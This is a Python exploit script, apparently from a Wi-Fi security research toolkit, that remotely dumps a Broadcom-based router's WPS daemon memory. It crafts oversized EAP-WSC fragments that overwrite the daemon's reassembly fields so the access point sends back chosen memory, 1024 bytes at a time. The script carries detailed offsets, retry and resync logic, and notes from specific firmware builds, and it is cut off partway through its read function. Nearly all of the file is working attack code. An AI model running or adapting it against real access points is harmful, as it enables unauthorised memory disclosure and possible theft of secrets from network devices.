#!/usr/bin/env python3
"""Multi-read dump: walk the daemon's memory one boot, 1024 bytes per read.

Each read needs total_received back at 0, so the loop is:

  reset   frag1 MF(12) + frag2 final(12)   -> totals zeroed, next_frag = msg_to_send
  stage 1 frag1 1398 + frag2 644           -> total_received = 0x808
  stage 2 8 bytes at 0x808                 -> next_frag = target-1398, frag_size = 1398+len
  stage 3 WPS_FRAG_ACK                     -> daemon sends `len` bytes from target

Chunk size stays below eap_frag_threshold (1398) so the leftover frag_size lets
the next reset's WPS_MSG fall through the FRAGMENTING guard.

Each read rewrites 32 bytes at target-32 with an EAPOL header before sending;
that is why reads walk forward from the start address.

usage:
  python probe_dump.py 0c:b9:37:xx:xx:xx --ssid 178FDF --start 0x80d77590 --chunks 12
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
import time
from collections import deque
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from probe_captures import capture_path  # noqa: E402
from wifit3_wpsplinter import _u32, _wsc  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402

FRAG_MAX = 1398
TR_SET = 0x808
HEAP_LO = 0x84000000
HEAP_HI = 0x86000000
# 1398 + length is the frag_size written for a read.  A build that enforces
# the WPS 2048-byte message cap rejects lengths above 650 at frag2.
MAX_CAPPED_LEN = 2048 - 1398
# A read leaves total_received = 0x810. Reader.reset() then appends 14 bytes
# at 0x810 and 12 at 0x81E, so the completed message body (frags+14 onward)
# is 0x81C bytes. A completion prefix wraps the tail in one vendor-extension
# attribute sized to end exactly at that boundary.
COMPLETION_LEN = 0x81C
# Compact read: one stage-1 payload writes next_frag/frag_size itself and
# leaves total_received = 0x800, so an empty final completes a 0x7F2 (2034)
# byte message -- under the WPS 2048-byte message cap that rejects the normal
# 0x81C completion.
COMPACT_PAYLOAD_LEN = 0x802
# The completed body is total_received (0x800) minus the 14-byte WpsEapHdr.
COMPACT_COMPLETION_LEN = 0x800 - 14
COMPACT_REST = COMPACT_PAYLOAD_LEN - FRAG_MAX
# payload[i] lands at frags_received[i + 14]. The first fragment copies from
# eap_msg + sizeof(WpsEapHdr) + LF_bytes, i.e. just past the 2-byte length
# field, into frags_received[14]; later fragments copy from eap_msg + 14 into
# the running total_received. wps_len counts the length field, so the first
# fragment still copies its whole chunk. Confirmed against
# dump_81f0cfac_1794182086.bin, where our own 0x41 filler starts at offset 14.
PAYLOAD_SKEW = 14
DEFAULT_LEN = 1024
FRAGS_ADDR = 0x81f0cfac
TAIL_ADDR = FRAGS_ADDR + 0x800
MC_DEV_OFF = 0x830 - 0x800
RESET_SETTLE = 0.15


class Reader:
    def __init__(self, transport, send, wait, log, session_id, debug=False):
        self.t = transport
        self._send = send
        self.wait = wait
        self.log = log
        self.debug = debug
        # Last exchange, always recorded; dumped when a stage fails so a
        # failure carries its ids/frames even without --debug.
        self.trace = deque(maxlen=16)

        async def traced_send(frame):
            self.trace.append(self._fmt_tx(frame))
            await send(frame)

        self.send = traced_send
        # Whether the reassembly is *known* to be dirty. Unknown at process
        # start: assume the daemon is fresh until a read proves otherwise.
        # A new session does not clear it -- the totals survive teardown.
        self.dirty_known = False
        # Parked-daemon detector: the last FACK id we saw that did not match the
        # id we were waiting for, and whether the signature has repeated.
        # See _note_fack(). Reset per session by session_started().
        self.parked_id: Optional[int] = None
        self.parked = False
        # Optional WSC body prefix placed at the start of the stage-1 payload.
        # The reset after a read completes the reassembly, so this is what
        # wps_processMsg sees. A vendor extension sized to COMPLETION_LEN
        # follows the prefix and hides the read's control words.
        self.completion_prefix = b""
        # Attribute ID used to wrap the read's control words after the prefix.
        # 0xFFFF is not a WPS attribute, so the parser should skip the tail;
        # a known vendor extension (0x1049) may try to parse garbage.
        self.completion_tail_attr = 0xFFFF
        # Adopt the FACK id instead of requiring tx_id+1 on the first
        # fragment. Needed when the WSC_START was a retransmission with a
        # stale id and the daemon's counter is ahead.
        self.resync = False
        # Do that automatically, once per session, instead of requiring the
        # flag. A retransmitted WSC_START is common enough that a strict first
        # fragment fails on a perfectly healthy daemon -- the frame is already
        # on the air and the FACK carries the counter, so take it. Guarded by
        # _note_fack() so a parked daemon is still caught, and by the
        # want-1 check so a retransmitted FACK is still ignored.
        self.auto_resync = True
        self.resynced = False
        self.session_started(session_id)

    def session_started(self, eap_id):
        # Live rule, measured with probe_ids.py on the EVW32C:
        #
        #   tx 1 (MF)     -> FACK 2
        #   tx 2 (last)   -> silence, but the daemon's counter still advanced
        #   tx 2 (repeat) -> ignored (retransmission filter)
        #   tx 3 (MF)     -> FACK 4
        #
        # So the daemon's id counter moves once per accepted frame, a FACK is
        # stamped one past the id we sent, and a non-MF fragment consumes an id
        # without answering. Model that as a single tx counter: send at
        # `tx_id`, bump, and a FACK for a fragment sent at N arrives at N+1.
        self.tx_id = eap_id & 0xFF
        self.last_id = self.tx_id
        self.session_dead = False
        # Set when a reset zeroed the totals but had to continue a dirty
        # reassembly to do it. The daemon's ~5 s timer then fires an
        # EAP-Failure, so the session cannot be read on (see reset()).
        self.session_spent = False
        # Whether the daemon's reassembly totals are known to be zero. Totals
        # are global and survive cleanUpSta(), so this is not implied by a new
        # session -- only by a reset that actually completed.
        self.clean = False
        # A parked daemon keeps re-FACKing the same id across sessions too, so
        # the warning is not cleared here. parked_id is: a new session restarts
        # the comparison.
        self.parked_id = None
        # One counter adoption per session: see fack()/_adopt_counter().
        self.resynced = False

    def bump(self) -> int:
        sent = self.tx_id
        self.tx_id = (self.tx_id + 1) & 0xFF
        return sent

    @staticmethod
    def _fmt_tx(frame: bytes) -> str:
        if len(frame) >= 18:
            return (f"[tx] len={len(frame)} id={frame[5]} "
                    f"op=0x{frame[16]:02x} flags=0x{frame[17]:02x}")
        return f"[tx] len={len(frame)}"

    @staticmethod
    def _fmt_rx(ev) -> str:
        if getattr(ev, "leave_frame", 0):
            return f"[rx] leave frame=0x{ev.leave_frame:02x} reason={ev.leave_reason}"
        if ev.eap is None:
            return "[rx] empty event"
        return (f"[rx] id={ev.eap.eap_id} code={ev.eap.eap_code} "
                f"op=0x{ev.eap.wsc_opcode:02x} "
                f"attrs={len(ev.eap.raw_wsc_attrs)}")

    def dump_trace(self) -> None:
        if not self.trace:
            return
        self.log("[-] last exchange:")
        for line in self.trace:
            self.log(f"    {line}")

    async def next_event(self, timeout):
        from wifit3.campaigns.probe.broadcom_wps import next_event
        ev = await next_event(self.t, timeout)
        if ev is not None:
            self.trace.append(self._fmt_rx(ev))
        return ev

    async def fack(self, timeout=None):
        timeout = self.wait if timeout is None else timeout
        want = self.tx_id & 0xFF
        deadline = time.monotonic() + timeout
        while (rem := deadline - time.monotonic()) > 0:
            ev = await self.next_event(min(0.5, rem))
            if ev is None:
                continue
            if getattr(ev, "leave_frame", 0):
                self.session_dead = True
                return None
            if self.debug and ev.eap is not None:
                print(f"    event id={ev.eap.eap_id} code={ev.eap.eap_code} op=0x{ev.eap.wsc_opcode:02x}")
            if ev.eap is None:
                continue
            # A Failure at the id we are waiting on is the daemon's answer to
            # our last frame; a Failure at any other id is stale.
            if ev.eap.eap_code == M.EAP_FAILURE and ev.eap.eap_id == want:
                self.session_dead = True
                return None
            if ev.eap.eap_code != M.EAP_REQUEST:
                continue
            if ev.eap.wsc_opcode != M.WSC_FRAG_ACK or ev.eap.raw_wsc_attrs:
                continue
            if ev.eap.eap_id != want:
                first_mismatch = self.parked_id is None
                if self._note_fack(ev.eap.eap_id, want):
                    return None      # parked: stop waiting, save the airtime
                # A FACK stamped at want-1 is the retransmission of the frame we
                # just sent (sta_retrans:527), not a counter we can adopt.
                if (self.auto_resync and not self.resynced and first_mismatch
                        and ev.eap.eap_id != ((want - 1) & 0xFF)):
                    self._adopt_counter(ev.eap.eap_id, want)
                    return ev
                continue
            self.last_id = ev.eap.eap_id
            return ev
        return None

    async def totals_clean(self, timeout=None):
        """Positive test of ``total_bytes_to_recv``, without reading anything.

        process_sta_msg reads the LF field only when total_bytes_to_recv is
        zero, and a first fragment carrying MF but *no* LF is rejected with
        EAP_FAILURE in exactly that case:

            if (apEapState->total_bytes_to_recv == 0) {
                if (!(wpsEapHdr->flags & EAP_WPS_FLAGS_LF)) return EAP_FAILURE;
            }

        So the daemon's answer discriminates in both directions:

            EAP-Failure at our id -> totals are zero (clean)   -> True
            WSC_FRAG_ACK           -> total_bytes_to_recv stale -> False
            silence / deauth       -> inconclusive              -> None

        A rejected frame is never copied, so a clean daemon stays clean. On a
        dirty one the frame *is* copied and total_received moves -- callers use
        this only immediately before a reset, where that is harmless.

        This exists because ``reset()`` infers success from silence, and on a
        unit whose FACK timer is already chattering silence is indistinguishable
        from a dropped frame. Silence is not proof; this is.
        """
        if self.session_dead:
            return None
        timeout = self.wait if timeout is None else timeout
        fid = self.bump()                    # id we send at; tx_id is now fid+1
        want = self.tx_id & 0xFF             # the daemon answers one past it
        self.t.drain()
        await self.send(_wsc(fid, b"\x00" * 12, mf=True))
        deadline = time.monotonic() + timeout
        while (rem := deadline - time.monotonic()) > 0:
            ev = await self.next_event(min(0.5, rem))
            if ev is None:
                continue
            if getattr(ev, "leave_frame", 0):
                return None
            if ev.eap is None:
                continue
            if self.debug:
                print(f"    [rx] id={ev.eap.eap_id} code={ev.eap.eap_code} "
                      f"op=0x{ev.eap.wsc_opcode:02x} attrs={len(ev.eap.raw_wsc_attrs)}")
            # The Failure answering our rejected fragment carries the id we
            # sent (fid) on the live r5714 daemon -- measured 2027-01-01:
            # tx id=7 -> rx id=7 code=4.  The model/EVW32C stamp it one past
            # (want).  Accept either: an EAP-Failure inside this short window
            # can only be the answer to the MF-without-LF probe.
            if ev.eap.eap_id not in (fid, want):
                continue
            if ev.eap.eap_code == M.EAP_FAILURE:
                return True
            if (ev.eap.eap_code == M.EAP_REQUEST
                    and ev.eap.wsc_opcode == M.WSC_FRAG_ACK
                    and not ev.eap.raw_wsc_attrs):
                return False
        return None

    async def fack_any(self, timeout=None):
        """First FACK, whatever id it carries; ignore session retransmissions.

        Used with ``resync`` when the daemon's counter is ahead of the id we
        seeded from a retransmitted WSC_START. An MF fragment is accepted
        unless its id is eap_id-1, and the FACK id is the new counter.
        """
        timeout = self.wait if timeout is None else timeout
        deadline = time.monotonic() + timeout
        while (rem := deadline - time.monotonic()) > 0:
            ev = await self.next_event(min(0.5, rem))
            if ev is None:
                continue
            if getattr(ev, "leave_frame", 0):
                self.session_dead = True
                return None
            if ev.eap is None:
                continue
            if self.debug:
                print(f"    [rx] id={ev.eap.eap_id} code={ev.eap.eap_code} "
                      f"op=0x{ev.eap.wsc_opcode:02x} "
                      f"attrs={len(ev.eap.raw_wsc_attrs)}")
            if ev.eap.eap_code == M.EAP_FAILURE:
                self.session_dead = True
                return None
            if ev.eap.eap_code != M.EAP_REQUEST:
                continue
            if ev.eap.wsc_opcode == M.WSC_START:
                continue    # the session's own retransmission
            if ev.eap.wsc_opcode == M.WSC_FRAG_ACK and not ev.eap.raw_wsc_attrs:
                self.last_id = ev.eap.eap_id
                return ev
        return None

    def _adopt_counter(self, eap_id: int, expected: int) -> None:
        """Take the daemon's id as authoritative after one mismatched FACK.

        A retransmitted WSC_START carries a stale id, so the counter we seeded
        from it can sit behind the daemon's. An MF fragment is accepted unless
        its id is ``eap_id - 1``, and the FACK is stamped from the daemon's own
        counter -- so a FACK at an id we did not predict *is* the counter.

        Adopting it keeps the frame we already paid for. This is deliberately
        once per session and only for the first mismatch: a daemon that repeats
        the same unexpected id is parked, not merely ahead, and
        ``_note_fack()`` flags that instead.
        """
        self.resynced = True
        self.tx_id = eap_id & 0xFF
        self.last_id = self.tx_id
        self.log(f"[=] resync: daemon answered id {eap_id}, expected "
                 f"{expected}; adopting its counter")

    def _note_fack(self, eap_id: int, expected: int) -> bool:
        """Track a FACK that arrived at an id we did not ask for.

        A daemon that answers the *same* id to two different sends is parked in
        its own send loop: ``process_sta_msg:882-891`` drops a WPS_MSG while
        FRAGMENTING with ``frag_size >= eap_frag_threshold`` and the send timer
        re-FACKs the last frame. It is not parsing our frames at all, so no id
        choice can help and the retry ladders are just spending airtime against
        the AP's tolerance. Detect it and let callers bail early.

        Returns True once the signature has been seen.
        """
        if eap_id == expected:
            return False
        if self.parked_id is None:
            self.parked_id = eap_id
        elif self.parked_id == eap_id:
            self.parked = True
            self.log(f"[-] daemon looks parked: it answers id {eap_id} to every "
                     "send; it is not parsing our frames. Restart the AP.")
        else:
            self.parked_id = eap_id
        return self.parked

    async def leak(self, expected_id, length, accept_short: bool = False):
        """Wait for a leak carrying ``length`` bytes at ``expected_id``.

        ``accept_short`` returns a shorter payload instead of discarding it.
        sendNextFrag writes a 32-byte EAPOL header at ``target-32``, so a read
        whose target sits near a boundary comes back truncated; the bytes are
        still real target memory, just fewer of them. Rejecting them turned a
        partial success into "no leak" with a misleading error. Callers that
        index the result by fixed stride must handle the short case themselves.
        """
        deadline = time.monotonic() + self.wait
        while (rem := deadline - time.monotonic()) > 0:
            ev = await self.next_event(min(0.5, rem))
            if ev is None:
                continue
            if getattr(ev, "leave_frame", 0):
                if self.debug:
                    print(f"    [rx] leave frame=0x{ev.leave_frame:02x} "
                          f"reason={ev.leave_reason}")
                return None
            if self.debug and ev.eap is not None:
                print(f"    [rx] id={ev.eap.eap_id} code={ev.eap.eap_code} "
                      f"op=0x{ev.eap.wsc_opcode:02x} "
                      f"attrs={len(ev.eap.raw_wsc_attrs)}")
            if ev.eap is None or ev.eap.eap_code != M.EAP_REQUEST:
                continue
            if ev.eap.eap_id != (expected_id & 0xFF):
                continue
            got = len(ev.eap.raw_wsc_attrs)
            if got == 0:
                continue
            if got != length:
                if not accept_short or got > length:
                    continue
                self.log(f"[!] short leak: {got} of {length} bytes "
                         "(sendNextFrag wrote its header at target-32)")
            self.last_id = ev.eap.eap_id
            return ev
        return None

    async def completion(self, expected_id, timeout=None):
        """Wait for the daemon's reaction to the final fragment.

        Returns ``(event, dropped)``. ``dropped`` is set when the daemon
        retransmits the FACK that our fragment was supposed to answer: that
        means the frame never reached it, and the caller must resend at the
        same id instead of advancing. Without this the id sequence runs one
        ahead of the daemon forever and every later FACK is ignored.

        A Failure or request is accepted at the sent id or one past it: the
        daemon increments eap_id before dispatching a completed message, so
        its reaction carries the incremented id. A FACK retransmission is
        only accepted at the sent id, and only without attributes -- the leak
        frame reuses opcode 0x06 but carries the leaked bytes. A
        deauth/disassoc is returned as-is (``event.eap is None``) so the
        caller can treat the unknown state as a failure.
        """
        timeout = self.wait if timeout is None else timeout
        expected = expected_id & 0xFF
        reply_id = (expected + 1) & 0xFF
        deadline = time.monotonic() + timeout
        request = None
        dropped = False
        settle_deadline = 0.0
        while True:
            now = time.monotonic()
            if now >= deadline:
                return request, dropped
            timeout = deadline - now
            if request is not None:
                if now >= settle_deadline:
                    return request, dropped
                timeout = min(timeout, settle_deadline - now)
            ev = await self.next_event(min(0.5, timeout))
            if ev is None:
                continue
            if getattr(ev, "leave_frame", 0):
                return ev, dropped
            if ev.eap is None:
                continue
            if self.debug:
                print(f"    completion id={ev.eap.eap_id} code={ev.eap.eap_code} "
                      f"op=0x{ev.eap.wsc_opcode:02x}")
            if ev.eap.eap_code == M.EAP_REQUEST \
                    and ev.eap.wsc_opcode == M.WSC_FRAG_ACK \
                    and not ev.eap.raw_wsc_attrs \
                    and ev.eap.eap_id == expected:
                # A retransmitted FACK is the whole answer: the fragment was
                # dropped. Waiting out the rest of the timeout only delays the
                # retry and, worse, swallows events the next attempt needs to
                # see (the stray ids that identify a parked daemon).
                return None, True
            if ev.eap.eap_id not in (expected, reply_id):
                # A FACK at an id we did not ask for is the parked-daemon
                # signature when it repeats. Bail instead of sitting here.
                if (ev.eap.eap_code == M.EAP_REQUEST
                        and ev.eap.wsc_opcode == M.WSC_FRAG_ACK
                        and not ev.eap.raw_wsc_attrs
                        and self._note_fack(ev.eap.eap_id, expected)):
                    return None, dropped
                continue
            if ev.eap.eap_code == M.EAP_FAILURE:
                return ev, dropped
            if ev.eap.eap_code == M.EAP_REQUEST \
                    and ev.eap.wsc_opcode in (M.WSC_START, M.WSC_MSG):
                request = ev
                settle_deadline = time.monotonic() + RESET_SETTLE

    def fresh_id(self):
        return (self.last_id + 3) & 0xFF

    async def reset(self) -> str:
        """Zero total_received / total_bytes_to_recv.

        Returns one of three outcomes, because "did it work" and "is the
        session still usable" are different questions and a single bool made
        callers treat a dead session as a live one:

          "clean"        totals zeroed; usable only if session_spent is False
          "clean-blind"  no FACK; the final's silent completion assumes the
                         totals are zero (the daemon's post-read behavior)
          "dead"         totals zeroed, but the daemon ended the session
          "failed"       state unknown, assume the worst

        process_frag() returns WPS_SUCCESS for a non-MF fragment and
        process_sta_msg() zeroes both totals *before* handing the reassembled
        buffer to wps_processMsg(). So the totals are clean even when the
        daemon answers nothing -- silence is the normal case here, because the
        garbage message makes wps_processMsg return WPS_CONT with no send.

        "clean" is not enough to read on. A reset that follows a read is a
        *continuation*: the daemon only reads the LF total while
        total_bytes_to_recv is zero, so the fragments land at total_received
        (0x810 after a read) instead of frags_received[0], and the final copy
        wipes last_sent/last_sent_len. The completion still zeroes the
        totals, but the ~5 s timer then times out and sends EAP-Failure.
        Such a reset sets ``session_spent``; ensure_clean() reseeds instead
        of reading on it. A reset on a fresh daemon is a normal reassembly
        and does not spend the session, so the STA slot is not churned.
        """
        was_dirty = self.dirty_known
        self.t.drain()
        await self.send(_wsc(self.bump(), b"\x00" * 12, declared=0xFFFF, mf=True))
        ev = await self.fack()
        if ev is None:
            if self.session_dead:
                return "failed"
            # The target does not FACK the first fragment of a reset that
            # follows a read. Send the final at the id the FACK would have
            # carried and watch for a reaction: silence means the final was
            # accepted and the totals are zero (the M1 completion is silent),
            # so the session can be used again.
            f2 = self.bump()
            for _ in range(3):
                self.t.drain()
                await self.send(_wsc(f2, b"\x00" * 12, mf=False))
                done, dropped = await self.completion(f2, timeout=min(1.0, self.wait))
                if dropped and done is None:
                    continue
                if done is not None and done.eap is not None:
                    self.clean = True
                    self.dirty_known = False
                    self.session_spent = False
                    self.session_dead = True
                    return "dead"
                if done is not None and done.eap is None:
                    self.clean = False
                    self.dirty_known = True
                    self.session_spent = False
                    self.session_dead = True
                    return "failed"
                self.clean = True
                self.dirty_known = False
                self.session_spent = was_dirty
                return "clean-blind"
            self.dirty_known = True
            return "failed"
        # The final fragment is the one frame with no FACK to confirm it, so it
        # is also the one that silently gets dropped.
        #
        # ap_eap_sm_sta_retrans() ignores any WPS frame whose id == eap_id - 1
        # while REASSEMBLING, treating it as a retransmission. If the final
        # lands one behind the daemon's counter it is discarded *forever* and
        # the daemon just keeps retransmitting the FACK we are answering --
        # exactly the "completion id=N op=0x06" loop seen on CGA2121E r5714.
        # Resending at the same id can never fix that, so: one same-id retry
        # for a genuinely lost frame, then step the id forward.
        for attempt in range(4):
            if self.parked:
                self.log("[-] reset: daemon is parked; not spending more frames")
                return "failed"
            f2 = self.bump()
            self.t.drain()
            await self.send(_wsc(f2, b"\x00" * 12, mf=False))
            done, dropped = await self.completion(f2)
            if self.parked:
                self.log("[-] reset: daemon is parked; not spending more frames")
                return "failed"
            if done is None and not dropped and self.parked_id is not None:
                # The daemon answered, but only at ids we never asked for.
                # That is not silence, so it is not a silent completion either.
                self.log("[-] reset: daemon answered only at stray ids "
                         f"({self.parked_id}); totals not confirmed")
                return "failed"
            if dropped and done is None:
                if attempt == 0:
                    # one same-id resend: a genuinely lost frame
                    self.tx_id = f2
                # afterwards the id advances, because a final that landed on
                # eap_id-1 is ignored by sta_retrans() and will never be
                # accepted at that id
                continue
            self.clean = True
            self.dirty_known = False
            self.session_spent = was_dirty
            self.t.drain()
            if done is not None and done.eap is None:
                # Deauth/disassoc: the daemon ended the session before the
                # completion could be observed, so whether the totals were
                # zeroed is unknown. Do not claim "clean".
                self.clean = False
                self.dirty_known = True
                self.session_spent = False
                self.session_dead = True
                return "failed"
            if done is not None and done.eap is not None:
                self.session_spent = False
                self.session_dead = True
                return "dead"
            return "clean"
        return "failed"

    def invalidate(self) -> None:
        """Mark the daemon's reassembly totals as unknown and dirty.

        Call this whenever a frame may have moved ``total_received`` without
        the totals being zeroed afterwards -- in practice every ``read()``.
        """
        self.clean = False
        self.dirty_known = True

    async def read_compact(self, target: int, length: int):
        """One-stage read: write next_frag/frag_size from the stage-1 copy.

        The second data fragment lands total_received on 0x800 (instead of
        0x810), so the message completed by reset_empty() is 0x7F2 = 2034
        bytes -- under the WPS 2048-byte message cap.
        """
        if not 1 <= length < FRAG_MAX:
            raise ValueError("read length must be between 1 and 1397")
        if target < FRAG_MAX or target + length > 0x100000000:
            raise ValueError("read range exceeds the 32-bit target address space")
        if self.session_dead:
            raise RuntimeError("read on a session the daemon already ended")
        if not self.clean:
            # A second read on a dirty reassembly is a continuation: its copy
            # lands at total_received and can overwrite the struct tail,
            # including send_data. This is the bug the verbose trace caught.
            raise RuntimeError("read_compact on a dirty reassembly; reset_empty first")
        self.invalidate()
        total_len = COMPACT_PAYLOAD_LEN
        first = FRAG_MAX
        rest = COMPACT_REST
        payload = bytearray(b"\x41" * total_len)
        if self.completion_prefix:
            if len(self.completion_prefix) + 4 > total_len:
                raise ValueError("completion prefix does not fit the payload")
            payload[:len(self.completion_prefix)] = self.completion_prefix
            ext_len = COMPACT_COMPLETION_LEN - len(self.completion_prefix) - 4
            if not 0 <= ext_len <= 0xFFFF:
                raise ValueError("completion prefix leaves an invalid extension length")
            at = len(self.completion_prefix)
            payload[at:at + 4] = _u32((self.completion_tail_attr << 16) | ext_len)
        # payload[i] lands at frags_received[i + 14]; the second fragment's
        # copy spans 0x584..0x810, so these writes reach the struct tail.
        # total_received is read back after the copy, hence the pre-add value.
        payload[0x804 - PAYLOAD_SKEW:0x808 - PAYLOAD_SKEW] = _u32(0x800 - rest)
        payload[0x808 - PAYLOAD_SKEW:0x80C - PAYLOAD_SKEW] = _u32(target - FRAG_MAX)
        payload[0x80C - PAYLOAD_SKEW:0x810 - PAYLOAD_SKEW] = _u32(FRAG_MAX + length)

        self.t.drain()
        fid = self.bump()
        if self.debug:
            print(f"    [tx] compact frag1 id={fid} len={first} declared=0xffff mf=1")
        await self.send(_wsc(fid, bytes(payload[:first]), declared=0xFFFF, mf=True))
        ev = await (self.fack_any() if self.resync else self.fack())
        if ev is None or ev.eap is None:
            self.log("[-] read_compact: no FACK for frag1")
            self.dump_trace()
            return None
        if self.resync:
            self.tx_id = ev.eap.eap_id
            self.last_id = ev.eap.eap_id
            self.resynced = True
        fid = self.bump()
        if self.debug:
            print(f"    [tx] compact frag2 id={fid} len={rest} mf=1")
        # Same id rule as the reset's final fragment: while REASSEMBLING,
        # sta_retrans() ignores a frame whose id is eap_id-1, and the daemon
        # answers with the FACK it already sent. Resending at the same id can
        # never clear that, so retry twice at the same id then step forward.
        #
        # fack() is strict (`eap_id == tx_id`) and bump() returns the current
        # id before incrementing, so a frame sent at N is answered at N+1.
        # Set tx_id explicitly per attempt instead of relying on rollback:
        # rolling back to N leaves fack() waiting for N and every reply is
        # silently discarded.
        ev = None
        for attempt in range(4):
            if self.parked:
                self.log("[-] read_compact: daemon is parked; not spending more frames")
                break
            if attempt >= 2:
                fid = (fid + 1) & 0xFF
            self.tx_id = (fid + 1) & 0xFF
            await self.send(_wsc(fid, bytes(payload[first:]), mf=True))
            ev = await self.fack()
            if ev is not None and ev.eap is not None:
                break
            self.t.drain()
        if ev is None or ev.eap is None:
            self.log("[-] read_compact: no FACK for frag2")
            self.dump_trace()
            return None
        self.t.drain()
        # The bare WPS_FRAG_ACK is the third place the same rule bites: if it
        # lands on eap_id-1 the daemon ignores it, re-FACKs, and no leak is
        # ever sent. Retry twice at the same id, then step forward.
        fid = self.bump()
        lev = None
        for attempt in range(4):
            if self.parked:
                self.log("[-] read_compact: daemon is parked; not spending more frames")
                break
            if attempt >= 2:
                fid = (fid + 1) & 0xFF
            self.tx_id = (fid + 1) & 0xFF
            if self.debug:
                print(f"    [tx] compact FRAG_ACK id={fid}")
            await self.send(_wsc(fid, b"", opcode=M.WSC_FRAG_ACK))
            lev = await self.leak(self.tx_id, length, accept_short=True)
            if lev is not None and lev.eap is not None:
                break
            self.t.drain()
        if lev is None or lev.eap is None:
            self.log(f"[-] read_compact: no {length}-byte leak "
                     f"(target header write or length mismatch)")
            self.dump_trace()
            return None
        return bytes(lev.eap.raw_wsc_attrs)

    async def reset_empty(self) -> str:
        """Complete a compact read with one empty non-MF fragment.

        total_received is 0x800, so the completed body is 0x7F2 (2034) bytes.
        Silence is success; a Failure/request at the sent id or one past it
        means the completion was not accepted.
        """
        if self.session_dead:
            return "failed"
        fid = self.bump()
        self.t.drain()
        await self.send(_wsc(fid, b"", mf=False))
        done, dropped = await self.completion(fid, timeout=min(1.0, self.wait))
        if dropped and done is None:
            self.log("[-] reset_empty: final FACK retransmitted (dropped)")
            self.dump_trace()
            return "failed"
        if done is not None and done.eap is not None:
            self.clean = True
            self.dirty_known = False
            self.session_spent = False
            self.session_dead = True
            return "dead"
        if done is not None and done.eap is None:
            self.clean = False
            self.dirty_known = True
            self.session_spent = False
            self.session_dead = True
            return "failed"
        # Silence is the designed success: the 2034-byte M1-shaped completion
        # made wps_processMsg return WPS_CONT with no send, and the daemon
        # zeroed both totals before calling it.  Do NOT confirm with
        # totals_clean() here: that probe draws an EAP-Failure from a clean
        # daemon, and the Failure ends the EAP session -- measured live on
        # CGA2121E r5714 (2027-01-01): tx id=7 -> rx id=7 code=4 right after
        # the probe, which turned every chained page into a dead session and a
        # multi-minute punishment window.  A dropped final is already caught
        # above (the daemon re-FACKs at the sent id); if the reassembly really
        # was dirty the next read's frag2 trips the length guard and the chain
        # stops cleanly.
        self.clean = True
        self.dirty_known = False
        self.session_spent = False
        return "clean"

    async def ensure_clean(self, resession) -> bool:
        """Leave the daemon's totals zero and a usable session behind.

        ``resession`` is an async callable that re-associates, re-enters WPS
        and reseeds this Reader through ``session_started``. Returns True only
        when ``read()`` may be called immediately.

        This is the only sanctioned way to get ready for a read. It makes at
        most one reset attempt: retries belong to the caller, which owns the
        pacing policy (the AP blacklists stations after a few back-to-back
        failed sessions). A reset that followed a read poisons the session it
        ran in (see reset()), so it is followed by a reseed; the reset already
        proved the totals zero, so no second reset is paid for.
        """
        if self.clean and not self.session_dead and not self.session_spent:
            return True
        if self.session_dead or self.session_spent:
            totals_zero = self.clean
            if not await resession():
                return False
            if totals_zero:
                self.clean = True
                self.dirty_known = False
                self.session_spent = False
                return True
        outcome = await self.reset()
        if outcome in ("clean", "clean-blind"):
            if self.session_spent:
                if not await resession():
                    return False
                self.clean = True
                self.session_spent = False
            # Silence is not proof. reset() infers success from the daemon
            # saying nothing, and on a unit whose FACK timer is chattering that
            # is indistinguishable from a dropped frame. Ask a question whose
            # two answers differ: an MF-without-LF fragment draws EAP_Failure
            # when the totals are zero and a FACK when they are not.
            verified = await self.totals_clean()
            if verified is not True:
                # One more round, then refuse. Reading on a dirty reassembly
                # trips process_frag's length guard, kills the session with
                # EAP_Failure and wastes the slot -- worse than admitting it.
                if not await resession():
                    return False
                retry = await self.reset()
                if retry in ("clean", "clean-blind", "dead"):
                    verified = await self.totals_clean()
                if verified is not True:
                    self.log("[-] ensure_clean: totals not confirmed zero "
                             f"(probe said {verified}); refusing to read")
                    self.clean = False
                    self.dirty_known = True
                    return False
            return True
        if outcome == "dead":
            # Totals are zero; only the session ended. A fresh WSC_START
            # is enough, no second reset.
            if not await resession():
                return False
            self.clean = True
            self.dirty_known = False
            self.session_spent = False
            return True
        self.session_dead = True
        return False

    async def read(self, target: int, length: int):
        """Leak `length` bytes from `target`.

        Geometry from ap_eap_sm.c, not from guesswork:

          process_frag copies to frags_received[total_received] from
          ``eap_msg + sizeof(WpsEapHdr) + LF_bytes``, so payload[i] lands at
          frags_received[i + 14]. A payload of TR_SET-14 bytes therefore leaves
          total_received = 0x808, and the next copy starts exactly on
          next_frag_to_send -- one 8-byte copy writes next_frag and frag_size
          together.

          sendNextFrag runs *after* ``frag_size -= eap_frag_threshold``, so the
          value written must be ``1398 + length``: the decrement leaves
          frag_size = length, which is below the threshold, so exactly `length`
          bytes go out and the next WPS_MSG passes the FRAGMENTING guard.
        """
        if not 1 <= length < FRAG_MAX:
            raise ValueError("read length must be between 1 and 1397")
        if target < FRAG_MAX or target + length > 0x100000000:
            raise ValueError("read range exceeds the 32-bit target address space")
        if self.session_dead:
            # A completed reassembly ends the session with an EAP-Failure; the
            # daemon will not answer anything else for that STA. Sending the
            # stage-1 fragments anyway just burns the id sequence, so refuse
            # loudly instead of returning None and looking like a dropped frame.
            raise RuntimeError(
                "read() on a session the daemon already ended; call ensure_clean() first")
        # The stage-2 copy leaves total_received = 0x810 and FRAGMENTING set
        # with frag_size = length, so the totals are dirty from here on -- even
        # if this read fails halfway.
        self.invalidate()
        total_len = TR_SET - PAYLOAD_SKEW     # 0x7FA
        first = min(FRAG_MAX, total_len)
        rest = total_len - first
        value = TR_SET - rest                 # keeps total_received at 0x808
        payload = bytearray(b"\x41" * total_len)
        if self.completion_prefix:
            if len(self.completion_prefix) + 4 > total_len:
                raise ValueError("completion prefix does not fit the stage-1 payload")
            payload[:len(self.completion_prefix)] = self.completion_prefix
            ext_len = COMPLETION_LEN - len(self.completion_prefix) - 4
            if not 0 <= ext_len <= 0xFFFF:
